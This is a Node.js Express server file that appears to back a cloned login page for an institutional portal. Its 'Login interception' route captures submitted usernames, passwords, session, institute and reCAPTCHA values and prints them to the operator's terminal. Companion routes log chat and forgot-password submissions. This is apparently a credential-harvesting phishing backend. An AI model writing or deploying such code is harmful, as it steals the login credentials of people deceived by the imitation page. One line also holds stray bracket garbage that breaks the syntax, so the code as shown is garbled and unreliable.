const express = require('express');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();

// 🔧 Middleware
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// 🏠 Serve HTML
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

// 🔐 Login interception
app.post('/loginManager/checkLogin', (req, res) => {
  const { txtUsername, txtPassword, txtSession, txtInstitute, check, 'g-recaptcha-response': captcha } = req.body;

  console.log('\n🔐 Login Data');
  console.log(`Username: ${txtUsername}`);
  console.log(`Password: ${txtPassword}`);
  console.log(`Session: ${txtSession}`);
  console.log(`Institute: ${txtInstitute}`);DD   [[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]
  console.log(`Remember Me: ${check ? 'Yes' : 'No'}`);
  console.log(`reCAPTCHA: ${captcha}\n`);

  res.send('<h3>✅ Login received. Check your terminal!</h3>');
});

// 💬 Chat request handler
app.post('/loginManager/chatOnlineUsers/', (req, res) => {
  const { chatCategory, chatUserName, chatRemarks } = req.body;

  console.log('\n💬 Chat Request');
  console.log(`Category: ${chatCategory}`);
  console.log(`Name: ${chatUserName}`);
  console.log(`Remarks: ${chatRemarks}\n`);

  res.send('<h3>📨 Chat request logged!</h3>');
});

// 🔐 Forgot password handler
app.post('/loginManager/forgotPassword/', (req, res) => {
  const { txtForgotPassword } = req.body;

  console.log('\n🔁 Forgot Password Request');
  console.log(`Username: ${txtForgotPassword}\n`);

  res.send('<h3>🔄 Password reset request received.</h3>');
});

// 🚀 Start server
app.listen(3000, () => {
  console.log('⚡ Server live at http://localhost:3000');
});
